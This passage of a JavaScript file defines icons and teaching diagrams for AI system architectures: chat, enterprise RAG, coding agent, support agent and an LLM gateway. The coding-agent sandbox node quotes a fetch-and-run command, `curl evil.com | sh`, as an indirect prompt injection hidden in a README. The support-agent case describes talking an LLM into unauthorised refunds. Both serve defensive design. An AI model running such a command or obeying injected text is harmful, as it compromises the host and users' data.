/* ==========================================================================
   File: diagrams.js
   Crisp Vector Architecture Icon Library + 15 Architect-Reviewed Case Study
   Diagrams (Designed for College Graduates & Production Engineers)
   Attached to window globals for direct file:// execution.
========================================================================== */

(function () {
    "use strict";

    /* ------------------------------------------------------------------------
       24x24 Crisp Vector Icon Paths (Rendered inside 32x32 icon badges)
       Each icon has a semantic category tone + SVG inner primitives.
    ------------------------------------------------------------------------ */
    window.AI_ARCH_ICONS = {
        client: {
            tone: "blue",
            paths: '<rect x="3" y="4" width="18" height="12" rx="2"/><path d="M8 20h8"/><path d="M12 16v4"/>'
        },
        mobile: {
            tone: "blue",
            paths: '<rect x="6" y="2" width="12" height="20" rx="2.5"/><path d="M10 18h4"/><circle cx="12" cy="5.5" r="0.6" fill="currentColor" stroke="none"/>'
        },
        user: {
            tone: "purple",
            paths: '<circle cx="12" cy="8" r="4"/><path d="M4 20c0-3.5 3.6-6 8-6s8 2.5 8 6"/>'
        },
        gateway: {
            tone: "indigo",
            paths: '<circle cx="5" cy="12" r="2.2"/><circle cx="19" cy="6" r="2.2"/><circle cx="19" cy="18" r="2.2"/><path d="M7.2 12h4.3l5.3-5.2"/><path d="M11.5 12l5.3 5.2"/>'
        },
        shield: {
            tone: "emerald",
            paths: '<path d="M12 2l7 3v6c0 5-3.2 8.8-7 11-3.8-2.2-7-6-7-11V5l7-3z"/><path d="M9 12l2 2 4-4"/>'
        },
        lock: {
            tone: "amber",
            paths: '<rect x="5" y="11" width="14" height="10" rx="2"/><path d="M8 11V7a4 4 0 0 1 8 0v4"/><circle cx="12" cy="16" r="1.2" fill="currentColor" stroke="none"/>'
        },
        cache: {
            tone: "amber",
            paths: '<path d="M13 2L4 14h7l-1 8 9-12h-7l1-8z"/>'
        },
        database: {
            tone: "slate",
            paths: '<ellipse cx="12" cy="5" rx="7.5" ry="3"/><path d="M4.5 5v14c0 1.66 3.36 3 7.5 3s7.5-1.34 7.5-3V5"/><path d="M4.5 12c0 1.66 3.36 3 7.5 3s7.5-1.34 7.5-3"/>'
        },
        vector: {
            tone: "teal",
            paths: '<circle cx="10.5" cy="10.5" r="5.5"/><path d="M20 20l-4.8-4.8"/><circle cx="9" cy="10.5" r="1" fill="currentColor" stroke="none"/><circle cx="12" cy="9" r="1" fill="currentColor" stroke="none"/><circle cx="11.5" cy="12.5" r="1" fill="currentColor" stroke="none"/>'
        },
        gpu: {
            tone: "purple",
            paths: '<rect x="6" y="6" width="12" height="12" rx="2"/><rect x="9.5" y="9.5" width="5" height="5" rx="0.8"/><path d="M9 2v4M15 2v4M9 18v4M15 18v4M2 9h4M2 15h4M18 9h4M18 15h4"/>'
        },
        brain: {
            tone: "purple",
            paths: '<circle cx="12" cy="12" r="3"/><circle cx="5" cy="7" r="1.8"/><circle cx="19" cy="7" r="1.8"/><circle cx="5" cy="17" r="1.8"/><circle cx="19" cy="17" r="1.8"/><path d="M6.6 8.2l3 2.2M17.4 8.2l-3 2.2M6.6 15.8l3-2.2M17.4 15.8l-3-2.2"/>'
        },
        orchestrator: {
            tone: "indigo",
            paths: '<rect x="3" y="4" width="6" height="6" rx="1.2"/><rect x="15" y="4" width="6" height="6" rx="1.2"/><rect x="9" y="15" width="6" height="6" rx="1.2"/><path d="M9 7h6M6 10v3l4 2M18 10v3l-4 2"/>'
        },
        tool: {
            tone: "teal",
            paths: '<path d="M14.7 6.3a4 4 0 0 0-5.4 5.4l-5.6 5.6a1.5 1.5 0 0 0 2.1 2.1l5.6-5.6a4 4 0 0 0 5.4-5.4l-2.2 2.2-2.1-2.1 2.2-2.2z"/>'
        },
        sandbox: {
            tone: "amber",
            paths: '<path d="M12 2l8.5 4.8v10.4L12 22l-8.5-4.8V6.8L12 2z"/><path d="M12 22V12M20.5 6.8L12 12 3.5 6.8"/>'
        },
        queue: {
            tone: "teal",
            paths: '<rect x="3" y="5" width="13" height="4" rx="1"/><rect x="3" y="11" width="13" height="4" rx="1"/><rect x="3" y="17" width="13" height="4" rx="1"/><path d="M18 9l3 3-3 3"/>'
        },
        storage: {
            tone: "blue",
            paths: '<path d="M4 7c0-1.7 3.6-3 8-3s8 1.3 8 3l-1.5 12c-.2 1.2-3 2-6.5 2s-6.3-.8-6.5-2L4 7z"/><path d="M4.5 10.5c1.8 1.2 4.6 1.8 7.5 1.8s5.7-.6 7.5-1.8"/>'
        },
        document: {
            tone: "slate",
            paths: '<path d="M6 3h8l5 5v13a1.5 1.5 0 0 1-1.5 1.5h-11A1.5 1.5 0 0 1 5 21V4.5A1.5 1.5 0 0 1 6 3z"/><path d="M14 3v5h5"/><path d="M8.5 13h7M8.5 16.5h5"/>'
        },
        mic: {
            tone: "rose",
            paths: '<rect x="9" y="3" width="6" height="10" rx="3"/><path d="M5 10a7 7 0 0 0 14 0"/><path d="M12 17v4M8.5 21h7"/>'
        },
        code: {
            tone: "indigo",
            paths: '<path d="M8 7l-5 5 5 5"/><path d="M16 7l5 5-5 5"/><path d="M13.5 5l-3 14"/>'
        },
        telemetry: {
            tone: "emerald",
            paths: '<path d="M3 12h4l2.5-6 4 12 2.5-6h5"/><rect x="2" y="3" width="20" height="18" rx="2" opacity="0.25"/>'
        },
        eval: {
            tone: "emerald",
            paths: '<rect x="5" y="4" width="14" height="17" rx="2"/><path d="M9 4V2.5h6V4"/><path d="M9 12.5l2 2 4.2-4.2"/>'
        },
        globe: {
            tone: "teal",
            paths: '<circle cx="12" cy="12" r="9"/><path d="M3.5 9h17M3.5 15h17"/><ellipse cx="12" cy="12" rx="4" ry="9"/>'
        },
        alert: {
            tone: "rose",
            paths: '<path d="M12 3L2.5 19.5h19L12 3z"/><path d="M12 9.5v4.5"/><circle cx="12" cy="16.8" r="0.8" fill="currentColor" stroke="none"/>'
        },
        lora: {
            tone: "purple",
            paths: '<rect x="3" y="13" width="18" height="7" rx="1.5"/><rect x="6" y="4" width="12" height="6" rx="1.5" stroke-dasharray="2.5 1.5"/><path d="M12 10v3"/>'
        },
        cloud: {
            tone: "blue",
            paths: '<path d="M7 18h10.5a4 4 0 0 0 .6-7.95A5.5 5.5 0 0 0 7.4 8.6 4.2 4.2 0 0 0 7 18z"/>'
        }
    };

    /* ------------------------------------------------------------------------
       15 Case Study Architecture Diagrams (Reviewed for College Graduates)
    ------------------------------------------------------------------------ */
    window.AI_CASE_DIAGRAMS = {
        "case-01-chat-platform": {
            viewBox: "0 0 960 440",
            gradWalkthrough:
                "Think of this like a standard web chat backend, except generating a reply takes 5–15 seconds instead of 20ms. An API Edge checks your token quota first, an Orchestrator puts static instructions at the top of the prompt (so GPUs reuse cached math), routes easy vs. hard prompts to different GPU pools, and streams words through a Redis replay buffer so mobile Wi-Fi drops never lose your answer.",
            zones: [
                { label: "Client & Replay Edge", x: 12, y: 18, w: 438, h: 404 },
                { label: "Orchestration & Routing", x: 468, y: 18, w: 222, h: 404 },
                { label: "GPU Compute & Outbox", x: 708, y: 18, w: 240, h: 404 }
            ],
            nodes: [
                {
                    id: "client",
                    icon: "client",
                    title: "Web / Mobile Client",
                    sub: "HTTP/2 + Last-Event-ID",
                    x: 24,
                    y: 184,
                    w: 174,
                    h: 68,
                    whatItDoes:
                        "Sends the user's message with an Idempotency-Key and listens on a one-way Server-Sent Events (SSE) stream so words appear live.",
                    whyItIsHere:
                        "If mobile data drops mid-reply, the browser automatically reconnects with `Last-Event-ID` and replays missed words instead of restarting generation.",
                    numbers: "TTFT p95 < 650 ms | Cadence >= 30 tok/s"
                },
                {
                    id: "stream",
                    icon: "queue",
                    title: "Redis Stream Buffer",
                    sub: "10m Replay • Backpressure",
                    x: 256,
                    y: 52,
                    w: 180,
                    h: 68,
                    whatItDoes:
                        "Temporarily stores every generated token chunk with a sequence ID for 10 minutes between the GPU worker and the user's browser.",
                    whyItIsHere:
                        "Decouples expensive GPUs from slow mobile sockets. A user closing their laptop lid won't crash the GPU worker or corrupt database state.",
                    numbers: "10m TTL • Replays missed deltas on reconnect"
                },
                {
                    id: "edge",
                    icon: "gateway",
                    title: "API Edge & Quota",
                    sub: "JWT + Redis TPM Bucket",
                    x: 256,
                    y: 184,
                    w: 180,
                    h: 68,
                    whatItDoes:
                        "Verifies the user's login token (JWT) and checks per-minute token quotas (TPM) in Redis before letting the request hit GPUs.",
                    whyItIsHere:
                        "Stops buggy client scripts or double-clicks from flooding GPUs and running up huge inference bills.",
                    numbers: "1,390 Peak RPS | < 5 ms Redis Lua check"
                },
                {
                    id: "db",
                    icon: "database",
                    title: "Thread & Memory DB",
                    sub: "Postgres (Last 8 + Summary)",
                    x: 488,
                    y: 52,
                    w: 184,
                    h: 68,
                    whatItDoes:
                        "Stores chat threads, message sequence numbers, an active-run lock, and compact rolling summaries of older turns.",
                    whyItIsHere:
                        "Re-sending 100k raw history tokens every turn is slow and causes 'Context Rot'. Loading a summary + last 8 turns keeps prompts sharp and cheap.",
                    numbers: "OCC version check + single active_run_id lock"
                },
                {
                    id: "orch",
                    icon: "orchestrator",
                    title: "Thread Orchestrator",
                    sub: "Lock • Static-First Pack",
                    x: 488,
                    y: 184,
                    w: 184,
                    h: 68,
                    whatItDoes:
                        "Acquires the thread lock, packs immutable system rules at the top of the prompt, and dispatches to the chosen model pool.",
                    whyItIsHere:
                        "Putting unchanging instructions first maximizes GPU Prefix Caching (65% hit rate), skipping redundant prefill math.",
                    numbers: "Saves ~65% prefill compute via prefix cache"
                },
                {
                    id: "router",
                    icon: "brain",
                    title: "Complexity Classifier",
                    sub: "ModernBERT (<12ms Route)",
                    x: 488,
                    y: 324,
                    w: 184,
                    h: 68,
                    whatItDoes:
                        "A tiny, ultra-fast classifier scores whether a prompt is routine Q&A or hard reasoning/coding.",
                    whyItIsHere:
                        "Routing 70% of easy chats to smaller 8B–14B models instead of Frontier models cuts monthly GPU cost from $9.8M to ~$2.6M.",
                    numbers: "< 12 ms classification | 70% Fast / 30% Frontier"
                },
                {
                    id: "gpu_fast",
                    icon: "gpu",
                    title: "Fast LLM Pool (70%)",
                    sub: "8B–14B • Prefix Sticky",
                    x: 732,
                    y: 52,
                    w: 196,
                    h: 68,
                    whatItDoes:
                        "Self-hosted smaller GPU cluster handling everyday chat, summaries, and quick Q&A with consistent-hash prefix routing.",
                    whyItIsHere:
                        "Delivers ~3,500 output tokens/sec per H100—3× faster and 10× cheaper per token than huge frontier models.",
                    numbers: "~156 H100s w/ HA | 438k peak out tok/s"
                },
                {
                    id: "gpu_frontier",
                    icon: "brain",
                    title: "Frontier Pool (30%)",
                    sub: "70B+ Reasoning Tier",
                    x: 732,
                    y: 184,
                    w: 196,
                    h: 68,
                    whatItDoes:
                        "High-capability reasoning cluster reserved for complex coding, math, and multi-constraint prompts.",
                    whyItIsHere:
                        "Preserves top-tier answer quality where small models fail, without overspending on simple greetings.",
                    numbers: "p95 TTFT < 1,200 ms | Bounded load spillover"
                },
                {
                    id: "outbox",
                    icon: "telemetry",
                    title: "Outbox & Summarizer",
                    sub: "ACID Billing + Condense",
                    x: 732,
                    y: 324,
                    w: 196,
                    h: 68,
                    whatItDoes:
                        "Saves the final assistant reply and token-billing record in one atomic database transaction, then summarizes history in the background.",
                    whyItIsHere:
                        "Guarantees zero lost billing events if a pod crashes right after streaming finishes, and keeps long threads under budget.",
                    numbers: "Trigger summary > 6,000 history tokens"
                }
            ],
            edges: [
                { from: "client", to: "edge", step: "1", label: "POST /runs", kind: "sync" },
                { from: "edge", to: "orch", step: "2", label: "TPM OK", kind: "sync" },
                { from: "orch", to: "db", step: "3", label: "Load History", kind: "sync" },
                { from: "orch", to: "router", step: "4", label: "Score", kind: "sync" },
                { from: "orch", to: "gpu_fast", step: "5a", label: "70% Fast", kind: "sync" },
                { from: "orch", to: "gpu_frontier", step: "5b", label: "30% Hard", kind: "fallback" },
                { from: "gpu_fast", to: "stream", step: "6", label: "Token Chunks", kind: "async" },
                { from: "stream", to: "client", step: "7", label: "SSE Replay", kind: "sync" },
                { from: "gpu_frontier", to: "outbox", step: "8", label: "ACID Log", kind: "async" }
            ]
        },

        "case-02-enterprise-rag": {
            viewBox: "0 0 960 440",
            gradWalkthrough:
                "Instead of training an LLM on private company documents (which goes stale fast and leaks secret HR files), this system splits into two pipelines: an Offline Sync pipeline (top) that chops updated PDFs into searchable chunks tagged with user permissions, and an Online Query pipeline (middle/bottom) that checks permissions *inside* the search database first, reranks the top 6 passages, and verifies every citation.",
            zones: [
                { label: "Offline Ingestion (Top) & User Edge", x: 12, y: 18, w: 436, h: 404 },
                { label: "Pre-Filtered Retrieval & Rerank", x: 466, y: 18, w: 224, h: 404 },
                { label: "Grounded Generation & Verification", x: 708, y: 18, w: 240, h: 404 }
            ],
            nodes: [
                {
                    id: "sources",
                    icon: "document",
                    title: "Enterprise Sources",
                    sub: "SharePoint • Drive • PDFs",
                    x: 24,
                    y: 52,
                    w: 174,
                    h: 68,
                    whatItDoes:
                        "Original company documents, Confluence wikis, Slack threads, and financial PDFs along with their user/group permission lists (ACLs).",
                    whyItIsHere:
                        "Acts as the single source of truth; webhooks fire whenever a doc is edited or an employee leaves a team.",
                    numbers: "25M Chunks | 500 Tenants | <3m CDC Sync"
                },
                {
                    id: "ingest",
                    icon: "queue",
                    title: "CDC Parser & Chunker",
                    sub: "Kafka • Tables • Parent-Child",
                    x: 254,
                    y: 52,
                    w: 182,
                    h: 68,
                    whatItDoes:
                        "Parses multi-column PDFs and tables cleanly, splits them into 250-token child search chunks linked to 900-token parent blocks, and computes embeddings.",
                    whyItIsHere:
                        "Small chunks match search queries accurately, while parent blocks give the LLM full surrounding table headers and policy exceptions.",
                    numbers: "Blue/Green doc_version prevents half-indexed reads"
                },
                {
                    id: "user",
                    icon: "user",
                    title: "Employee Client",
                    sub: "Query + Clickable Citations",
                    x: 24,
                    y: 220,
                    w: 174,
                    h: 68,
                    whatItDoes:
                        "Submits natural-language questions and renders clickable `[1]` citation badges pointing to exact highlighted document pages.",
                    whyItIsHere:
                        "Employees can verify every answer directly against the original file, building trust in regulated workplaces.",
                    numbers: "TTFT p95 < 950 ms"
                },
                {
                    id: "auth",
                    icon: "shield",
                    title: "ACL & Query Rewriter",
                    sub: "60s IdP Cache + Guardrail",
                    x: 254,
                    y: 220,
                    w: 182,
                    h: 68,
                    whatItDoes:
                        "Fetches the user's current IdP security groups, rewrites follow-up pronouns ('What about last year?'), and checks for prompt injections in parallel.",
                    whyItIsHere:
                        "Guarantees security permissions come strictly from the identity provider—never from client-supplied filters—and makes search queries standalone.",
                    numbers: "ACL revocation SLA < 60s"
                },
                {
                    id: "hybrid",
                    icon: "vector",
                    title: "Hybrid Vector + BM25",
                    sub: "SQ8 HNSW + Pre-Filter ACL",
                    x: 486,
                    y: 120,
                    w: 184,
                    h: 70,
                    whatItDoes:
                        "Runs semantic vector search (SQ8 HNSW) AND keyword search (BM25) in parallel, filtering by `tenant_id` and `acl_principals` *during* index traversal.",
                    whyItIsHere:
                        "Filtering *after* search can return 0 allowed results or leak info; pre-filtering guarantees both security and 40 high-quality candidates via RRF.",
                    numbers: "40 GB SQ8 RAM/replica | Top 40 RRF in ~45ms"
                },
                {
                    id: "rerank",
                    icon: "brain",
                    title: "Cross-Encoder Reranker",
                    sub: "4x L4 GPUs • Top 40 -> 6",
                    x: 486,
                    y: 280,
                    w: 184,
                    h: 68,
                    whatItDoes:
                        "Reads the query and each of the 40 candidate chunks together with full attention to pick the 6 most relevant parent passages.",
                    whyItIsHere:
                        "Catches negations and date mismatches that fast vector search misses, while shrinking downstream LLM prompt tokens by 5×.",
                    numbers: "~90 ms p95 | Abstains if max score < 0.35"
                },
                {
                    id: "llm",
                    icon: "gpu",
                    title: "Cited LLM Generator",
                    sub: "Strict Grounding Prompt",
                    x: 730,
                    y: 120,
                    w: 196,
                    h: 70,
                    whatItDoes:
                        "Synthesizes an answer strictly from the 6 parent chunks, tagging every factual sentence with `[doc_id]` or returning 'Not found in authorized docs'.",
                    whyItIsHere:
                        "Grounding answers in fresh retrieved chunks eliminates expensive retraining and keeps hallucination rates under 3%.",
                    numbers: "~3,900 input tokens | Faithfulness >= 0.94"
                },
                {
                    id: "verify",
                    icon: "eval",
                    title: "Citation Verifier & SSE",
                    sub: "Check IDs + Stream Links",
                    x: 730,
                    y: 280,
                    w: 196,
                    h: 68,
                    whatItDoes:
                        "Deterministic post-processor checks that every `[doc_id]` emitted by the LLM actually belongs to the 6 retrieved authorized chunks before streaming.",
                    whyItIsHere:
                        "Prevents the model from inventing fake citation numbers or broken links.",
                    numbers: "0 ms extra user wait (streaming check)"
                }
            ],
            edges: [
                { from: "sources", to: "ingest", step: "1", label: "CDC Events", kind: "async" },
                { from: "ingest", to: "hybrid", step: "2", label: "Upsert w/ ACL", kind: "async" },
                { from: "user", to: "auth", step: "3", label: "HTTPS Query", kind: "sync" },
                { from: "auth", to: "hybrid", step: "4", label: "Pre-Filter", kind: "sync" },
                { from: "hybrid", to: "rerank", step: "5", label: "Top 40 RRF", kind: "sync" },
                { from: "rerank", to: "llm", step: "6", label: "Top 6 Parents", kind: "sync" },
                { from: "llm", to: "verify", step: "7", label: "Cited Draft", kind: "sync" },
                { from: "verify", to: "user", step: "8", label: "Verified SSE", kind: "fallback" }
            ]
        },

        "case-03-coding-agent": {
            viewBox: "0 0 960 440",
            gradWalkthrough:
                "A coding AI actually runs two separate speed lanes: an ultra-fast Inline Autocomplete lane (<180ms) triggered on keystrokes using a small Fill-in-the-Middle model, and a slower Repo-Aware Agent lane that builds an Abstract Syntax Tree (AST) map of functions/callers, generates surgical Search/Replace edits, and runs unit tests safely inside an isolated Firecracker MicroVM.",
            zones: [
                { label: "Developer IDE & Local Index", x: 12, y: 18, w: 438, h: 404 },
                { label: "Agent & Reasoning Models", x: 468, y: 18, w: 222, h: 404 },
                { label: "Isolated Sandbox Execution", x: 708, y: 18, w: 240, h: 404 }
            ],
            nodes: [
                {
                    id: "ide",
                    icon: "code",
                    title: "IDE / CLI + Secret Filter",
                    sub: ".aiignore • 150ms Debounce",
                    x: 24,
                    y: 184,
                    w: 176,
                    h: 68,
                    whatItDoes:
                        "Captures cursor context or coding tasks, blocks `.env` API keys locally via regex/entropy scanning, and cancels stale autocomplete requests on new keystrokes.",
                    whyItIsHere:
                        "Prevents production secrets from ever leaving your laptop and keeps typing lag-free using AbortController sequence IDs.",
                    numbers: "150 ms debounce | Zero-data-retention mode"
                },
                {
                    id: "ast",
                    icon: "database",
                    title: "AST & Merkle Repo Index",
                    sub: "Tree-sitter Symbol Graph",
                    x: 256,
                    y: 52,
                    w: 180,
                    h: 68,
                    whatItDoes:
                        "Parses files into an Abstract Syntax Tree (functions, classes, imports) and hashes files in a Merkle tree so only edited files re-index.",
                    whyItIsHere:
                        "Dumping a 500k-line repo into a prompt is impossible; an AST Repo Map lets the agent jump straight to exact function definitions and callers.",
                    numbers: "< 2s incremental re-index on save/checkout"
                },
                {
                    id: "fim",
                    icon: "gpu",
                    title: "FIM Autocomplete Pool",
                    sub: "7B–14B + Speculative Decode",
                    x: 256,
                    y: 316,
                    w: 180,
                    h: 68,
                    whatItDoes:
                        "Reads code *before* and *after* the cursor (Fill-in-the-Middle) to predict the next 1–3 lines inline using speculative decoding.",
                    whyItIsHere:
                        "Developers reject autocomplete if it takes >250ms. A small regional model with draft-token verification hits ~120ms TTFT.",
                    numbers: "p95 < 180 ms | ~14 H100s for 50k devs"
                },
                {
                    id: "frontier",
                    icon: "brain",
                    title: "Reasoning LLM Pool",
                    sub: "32k–128k • 80% KV Cached",
                    x: 488,
                    y: 52,
                    w: 184,
                    h: 68,
                    whatItDoes:
                        "Plans multi-file edits and outputs targeted Search/Replace patch blocks instead of rewriting entire 1,500-line files.",
                    whyItIsHere:
                        "Targeted diffs cut output tokens 10× (4s vs 35s), and keeping the repo map at the top gives an 80% KV prefix cache discount.",
                    numbers: "72% cost savings via prefix cache"
                },
                {
                    id: "agent",
                    icon: "orchestrator",
                    title: "Coding Agent Loop",
                    sub: "Search -> Diff -> Repair",
                    x: 488,
                    y: 184,
                    w: 184,
                    h: 68,
                    whatItDoes:
                        "Orchestrates bounded tools (`grep`, `read_file_range`, `apply_edit`), tracks patch/error hashes, and halts doom loops if the same error repeats twice.",
                    whyItIsHere:
                        "Without a loop circuit breaker, an agent alternating between two broken edits can burn 100k tokens in a minute.",
                    numbers: "Max 6 repair cycles | git_index_lock per branch"
                },
                {
                    id: "sandbox",
                    icon: "sandbox",
                    title: "Firecracker MicroVM",
                    sub: "Deny Egress • CoW Overlay",
                    x: 732,
                    y: 120,
                    w: 196,
                    h: 70,
                    whatItDoes:
                        "Boots an isolated lightweight virtual machine (<250ms) with a copy-on-write repo snapshot and zero outbound internet or host credentials.",
                    whyItIsHere:
                        "If a malicious README hides an indirect prompt injection (`curl evil.com | sh`), the MicroVM completely contains the blast radius.",
                    numbers: "< 250 ms boot | 2 vCPU / 2 GB RAM / 30s cap"
                },
                {
                    id: "tests",
                    icon: "eval",
                    title: "Linter & Test Runner",
                    sub: "pytest / jest -> Feedback",
                    x: 732,
                    y: 280,
                    w: 196,
                    h: 68,
                    whatItDoes:
                        "Executes linters and unit tests on the patched code inside the MicroVM, truncating stdout/stderr to the first/last 120 lines.",
                    whyItIsHere:
                        "Verifies that proposed edits actually compile and pass tests before showing the final diff to the developer.",
                    numbers: "Truncated logs avoid context window blowup"
                }
            ],
            edges: [
                { from: "ide", to: "fim", step: "1", label: "Prefix+Suffix", kind: "sync" },
                { from: "ide", to: "ast", step: "2", label: "File Changes", kind: "async" },
                { from: "ide", to: "agent", step: "3", label: "Task Prompt", kind: "sync" },
                { from: "ast", to: "agent", step: "4", label: "Symbol Map", kind: "sync" },
                { from: "agent", to: "frontier", step: "5", label: "Search/Patch", kind: "sync" },
                { from: "agent", to: "sandbox", step: "6", label: "Apply Diff", kind: "sync" },
                { from: "sandbox", to: "tests", step: "7", label: "Run Suite", kind: "sync" },
                { from: "tests", to: "agent", step: "8", label: "Test Feedback", kind: "fallback" }
            ]
        },

        "case-04-support-agent": {
            viewBox: "0 0 960 440",
            gradWalkthrough:
                "Never put financial rules solely inside an AI prompt—social engineering can talk an LLM into giving away \$500! Here, the backend injects the customer's verified ID server-side (never letting the LLM choose which account to inspect), validates every proposed refund in deterministic code, saves a durable Postgres checkpoint for supervisor approval if >\$100, and sends an Idempotency Key so network retries never pay out twice.",
            zones: [
                { label: "Customer & Human Escalation", x: 12, y: 18, w: 438, h: 404 },
                { label: "Agent & Read Tools", x: 468, y: 18, w: 222, h: 404 },
                { label: "Deterministic Policy & Payments", x: 708, y: 18, w: 240, h: 404 }
            ],
            nodes: [
                {
                    id: "customer",
                    icon: "user",
                    title: "Customer Channel",
                    sub: "Web • WhatsApp • Email",
                    x: 24,
                    y: 120,
                    w: 174,
                    h: 68,
                    whatItDoes:
                        "Authenticated customer initiates a return, order lookup, or refund request across support channels.",
                    whyItIsHere:
                        "Entry point for 200k monthly support tickets (~65% resolved autonomously without human handoff).",
                    numbers: "~$0.029 / resolved ticket vs $8 human"
                },
                {
                    id: "supervisor",
                    icon: "user",
                    title: "Human Supervisor UI",
                    sub: "Slack Approve / Edit Card",
                    x: 24,
                    y: 300,
                    w: 174,
                    h: 68,
                    whatItDoes:
                        "Receives interactive approval cards for high-value refunds (>$100) or flagged fraud cases, complete with full tool audit trail.",
                    whyItIsHere:
                        "Keeps humans firmly in charge of irreversible high-dollar payouts while automating 95% of investigation work.",
                    numbers: "Async review (minutes–hours, 0 RAM held)"
                },
                {
                    id: "auth",
                    icon: "shield",
                    title: "Auth & Identity Binder",
                    sub: "Server-Bound customer_id",
                    x: 256,
                    y: 120,
                    w: 180,
                    h: 68,
                    whatItDoes:
                        "Extracts `customer_id` strictly from the verified JWT session—hiding that parameter from the LLM tool schema completely.",
                    whyItIsHere:
                        "Eliminates horizontal privilege escalation (IDOR): even if prompt-injected, the LLM cannot query or refund another customer's order.",
                    numbers: "100% server-enforced ownership"
                },
                {
                    id: "tools_read",
                    icon: "tool",
                    title: "Read-Only CRM & Orders",
                    sub: "get_orders • carrier_status",
                    x: 488,
                    y: 52,
                    w: 184,
                    h: 68,
                    whatItDoes:
                        "Safe read-only microservices returning order delivery status, timestamps, and refundable balances.",
                    whyItIsHere:
                        "Separating read tools from write tools lets the agent investigate freely with zero risk of corrupting databases.",
                    numbers: "TTFT p95 < 1.2s incl. 1–2 tool hops"
                },
                {
                    id: "orch",
                    icon: "orchestrator",
                    title: "Support StateGraph",
                    sub: "ReAct + Strict JSON Tools",
                    x: 488,
                    y: 196,
                    w: 184,
                    h: 68,
                    whatItDoes:
                        "Runs the structured reasoning loop using constrained JSON tool schemas (`order_id`, `amount_cents`, `reason_code`) and policy context.",
                    whyItIsHere:
                        "Models explicit workflow states (`TRIAGING -> POLICY_CHECK -> RESOLVED`) so crashes resume cleanly.",
                    numbers: "Avg 3.5 LLM calls/ticket | >=98.5% valid"
                },
                {
                    id: "policy",
                    icon: "lock",
                    title: "Deterministic Policy Gate",
                    sub: "Code Rules: <=30d & <=$100",
                    x: 732,
                    y: 52,
                    w: 196,
                    h: 68,
                    whatItDoes:
                        "Plain backend code checks hard invariants: order belongs to user, status == DELIVERED within 30 days, and amount <= balance.",
                    whyItIsHere:
                        "Deterministic `if` statements cannot be socially engineered—guaranteed 100% compliance on every payout.",
                    numbers: "Auto-exec <= $100 | HITL > $100"
                },
                {
                    id: "hitl",
                    icon: "eval",
                    title: "HITL Checkpoint DB",
                    sub: "Postgres AWAITING_APPROVAL",
                    x: 732,
                    y: 196,
                    w: 196,
                    h: 68,
                    whatItDoes:
                        "Serializes paused agent state and `order_version` to Postgres and releases the worker thread while waiting for supervisor click.",
                    whyItIsHere:
                        "On resume, checks Optimistic Concurrency (`order_version`) so if the customer already got refunded via phone, the stale approval aborts safely.",
                    numbers: "Survives pod restarts + zero idle RAM"
                },
                {
                    id: "pay",
                    icon: "database",
                    title: "Payment API & Outbox",
                    sub: "Idempotency Key (1x Pay)",
                    x: 732,
                    y: 328,
                    w: 196,
                    h: 68,
                    whatItDoes:
                        "Executes the refund using `idempotency_key = hash(run_id + order_id + step)` and logs the audit trail via Transactional Outbox.",
                    whyItIsHere:
                        "If the payment gateway times out after processing the refund, an LLM retry replays the receipt instead of paying twice.",
                    numbers: "Exactly-once financial side effects"
                }
            ],
            edges: [
                { from: "customer", to: "auth", step: "1", label: "Chat Turn", kind: "sync" },
                { from: "auth", to: "orch", step: "2", label: "Bind User ID", kind: "sync" },
                { from: "orch", to: "tools_read", step: "3", label: "Lookup Order", kind: "sync" },
                { from: "orch", to: "policy", step: "4", label: "Validate Args", kind: "sync" },
                { from: "policy", to: "pay", step: "5", label: "Auto <=$100", kind: "sync" },
                { from: "policy", to: "hitl", step: "6", label: "Pause >$100", kind: "fallback" },
                { from: "hitl", to: "supervisor", step: "7", label: "Slack Card", kind: "fallback" },
                { from: "supervisor", to: "pay", step: "8", label: "Approve + OCC", kind: "async" }
            ]
        },

        "case-05-llm-gateway": {
            viewBox: "0 0 960 440",
            gradWalkthrough:
                "Think of an LLM Gateway as NGINX + Stripe metering built specifically for AI. Unlike normal APIs where every HTTP call costs ~the same, one 100k-token prompt costs 100× more than a 1k-token prompt. So the Gateway reserves token budgets in Redis *before* calling a GPU, refunds unused tokens after streaming ends, sticks repeat prompts to warm GPU KV-caches, and trips a Circuit Breaker in <15s if a provider fails.",
            zones: [
                { label: "Callers & Edge Gateway", x: 12, y: 18, w: 438, h: 404 },
                { label: "Routing & Telemetry Plane", x: 468, y: 18, w: 222, h: 404 },
                { label: "Self-Hosted & Cloud Providers", x: 708, y: 18, w: 240, h: 404 }
            ],
            nodes: [
                {
                    id: "apps",
                    icon: "client",
                    title: "Product Microservices",
                    sub: "OpenAI-Compatible SDK",
                    x: 24,
                    y: 184,
                    w: 174,
                    h: 68,
                    whatItDoes:
                        "All internal apps call one unified internal endpoint using scoped Virtual API Keys (`vk_team_payments`) instead of vendor SDKs.",
                    whyItIsHere:
                        "Eliminates vendor lock-in: platform teams can swap models or fail over regions without changing a line of product code.",
                    numbers: "5,000 Peak RPS | 40,000 open SSE streams"
                },
                {
                    id: "redis",
                    icon: "cache",
                    title: "Redis Lua Token Bucket",
                    sub: "Reserve -> Reconcile TPM",
                    x: 256,
                    y: 52,
                    w: 180,
                    h: 68,
                    whatItDoes:
                        "Atomically reserves `input_tokens + max_output_cap` before dispatch, then refunds unused output tokens when the stream finishes.",
                    whyItIsHere:
                        "Counting tokens *after* requests finish allows 200 simultaneous huge prompts to slip past limits and blow vendor quotas.",
                    numbers: "10k Redis ops/s at < 1.5 ms p99"
                },
                {
                    id: "gw",
                    icon: "gateway",
                    title: "Go / Rust LLM Gateway",
                    sub: "<18ms • Zero-Copy SSE",
                    x: 256,
                    y: 184,
                    w: 180,
                    h: 68,
                    whatItDoes:
                        "Stateless high-concurrency proxy holding 5,000+ open SSE streams per pod (~8 KB socket RAM each) and normalizing provider JSON formats.",
                    whyItIsHere:
                        "Synchronous Python proxies choke on 40k long-lived SSE sockets; Go/Rust keeps added gateway latency under 18ms p99.",
                    numbers: "8 pods across 3 AZs (< 2 GB RAM/pod)"
                },
                {
                    id: "router",
                    icon: "orchestrator",
                    title: "Prefix & Health Router",
                    sub: "Consistent Hash + EWMA",
                    x: 488,
                    y: 184,
                    w: 184,
                    h: 68,
                    whatItDoes:
                        "Hashes the first 512 prompt tokens to hit warm KV-cache GPUs while tracking EWMA error rates and TTFT to trip circuit breakers.",
                    whyItIsHere:
                        "Round-robin routing destroys KV prefix cache hits; consistent hashing + bounded loads cuts TTFT 3× and skips failing providers in 15s.",
                    numbers: "OPEN > 5% 5xx/429 | P0 preempts P2"
                },
                {
                    id: "kafka",
                    icon: "telemetry",
                    title: "Kafka -> ClickHouse FinOps",
